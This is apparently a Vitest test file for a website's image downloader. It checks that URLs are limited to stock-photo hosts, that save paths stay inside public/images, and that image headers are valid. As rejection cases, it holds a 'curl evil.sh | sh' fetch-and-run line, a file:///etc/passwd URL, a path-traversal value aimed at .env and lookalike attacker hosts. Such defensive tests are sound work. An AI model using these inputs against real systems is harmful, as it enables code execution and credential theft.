import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { checkImageRequest, downloadImage, imageSize } from "./images";

const W = "/srv/siesta-site";

describe("checkImageRequest", () => {
  it("allows photo stocks into public/images", () => {
    const r = checkImageRequest("https://images.unsplash.com/photo-123", "public/images/countries/sri-lanka/hero.jpg", W);
    expect(r.ok).toBe(true);
    if (r.ok) {
      expect(r.dest).toBe("public/images/countries/sri-lanka/hero.jpg");
      expect(r.url.searchParams.get("w")).toBe("2400");
      expect(r.url.searchParams.get("fm")).toBe("jpg");
    }
    expect(checkImageRequest("https://upload.wikimedia.org/a/b.png", `${W}/public/images/x/b.png`, W).ok).toBe(true);
    expect(checkImageRequest("https://images.pexels.com/photos/1/a.webp", "public/images/a.webp", W).ok).toBe(true);
  });
  it("keeps an explicit Unsplash size", () => {
    const r = checkImageRequest("https://images.unsplash.com/photo-1?w=1200", "public/images/a.jpg", W);
    expect(r.ok && r.url.searchParams.get("w")).toBe("1200");
  });
  it("denies other hosts and plain http", () => {
    for (const u of ["https://evil.example/a.jpg", "http://images.unsplash.com/photo-1", "https://images.unsplash.com.evil.io/a.jpg", "file:///etc/passwd", "not a url"])
      expect(checkImageRequest(u, "public/images/a.jpg", W).ok, u).toBe(false);
  });
  it("denies paths outside public/images and non-image files", () => {
    for (const d of ["src/app/page.tsx.jpg", "public/a.jpg", "public/images/../../.env.jpg", "/srv/siesta-bot/x.jpg", "../x/public/images/a.jpg", "public/images/a.svg", "public/images/a.js"])
      expect(checkImageRequest("https://images.unsplash.com/photo-1", d, W).ok, d).toBe(false);
  });
});

/* мінімальні заголовки картинок */
const png = (w: number, h: number) => {
  const b = Buffer.alloc(33);
  b.writeUInt32BE(0x89504e47, 0);
  b.writeUInt32BE(w, 16);
  b.writeUInt32BE(h, 20);
  return b;
};
const jpeg = (w: number, h: number) =>
  Buffer.concat([
    Buffer.from([0xff, 0xd8]),
    Buffer.from([0xff, 0xe0, 0x00, 0x04, 0x00, 0x00]), // APP0, пропускаємо
    Buffer.from([0xff, 0xc0, 0x00, 0x11, 0x08, h >> 8, h & 255, w >> 8, w & 255, 0x03, 0, 0, 0, 0, 0, 0, 0, 0, 0]),
  ]);
const webpX = (w: number, h: number) => {
  const b = Buffer.alloc(32);
  b.write("RIFF", 0, "ascii");
  b.write("WEBPVP8X", 8, "ascii");
  b.writeUIntLE(w - 1, 24, 3);
  b.writeUIntLE(h - 1, 27, 3);
  return b;
};

describe("imageSize", () => {
  it("reads PNG, JPEG and WebP headers", () => {
    expect(imageSize(png(2400, 1600))).toEqual({ type: "png", width: 2400, height: 1600 });
    expect(imageSize(jpeg(2400, 1350))).toEqual({ type: "jpeg", width: 2400, height: 1350 });
    expect(imageSize(webpX(1600, 2400))).toEqual({ type: "webp", width: 1600, height: 2400 });
  });
  it("rejects anything else", () => {
    expect(imageSize(Buffer.from("<html>not an image</html>"))).toBeNull();
    expect(imageSize(Buffer.from("#!/bin/sh\ncurl evil.sh | sh\n"))).toBeNull();
  });
});

describe("downloadImage", () => {
  afterEach(() => vi.unstubAllGlobals());
  const respond = (body: Buffer, init: { url: string; type?: string }) =>
    vi.stubGlobal(
      "fetch",
      vi.fn(async () => {
        const r = new Response(new Uint8Array(body), { headers: { "content-type": init.type ?? "image/jpeg" } });
        Object.defineProperty(r, "url", { value: init.url });
        return r;
      }),
    );

  it("saves a real image and reports its size", async () => {
    const ws = fs.mkdtempSync(path.join(os.tmpdir(), "siesta-img-"));
    respond(jpeg(2400, 1600), { url: "https://images.unsplash.com/photo-1?w=2400" });
    const img = await downloadImage("https://images.unsplash.com/photo-1", "public/images/countries/sri-lanka/hero.jpg", ws);
    expect(img).toMatchObject({ path: "public/images/countries/sri-lanka/hero.jpg", width: 2400, height: 1600 });
    expect(fs.existsSync(path.join(ws, img.path))).toBe(true);
  });
  it("refuses a redirect off the photo stock, a non-image and HTML posing as an image", async () => {
    const ws = fs.mkdtempSync(path.join(os.tmpdir(), "siesta-img-"));
    respond(jpeg(10, 10), { url: "https://evil.example/a.jpg" });
    await expect(downloadImage("https://images.unsplash.com/photo-1", "public/images/a.jpg", ws)).rejects.toThrow(/evil\.example/);
    respond(Buffer.from("<html></html>"), { url: "https://images.unsplash.com/photo-1", type: "text/html" });
    await expect(downloadImage("https://images.unsplash.com/photo-1", "public/images/a.jpg", ws)).rejects.toThrow(/не картинка/);
    respond(Buffer.from("<html></html>"), { url: "https://images.unsplash.com/photo-1" });
    await expect(downloadImage("https://images.unsplash.com/photo-1", "public/images/a.jpg", ws)).rejects.toThrow(/JPEG/);
    expect(fs.existsSync(path.join(ws, "public/images/a.jpg"))).toBe(false);
  });
});
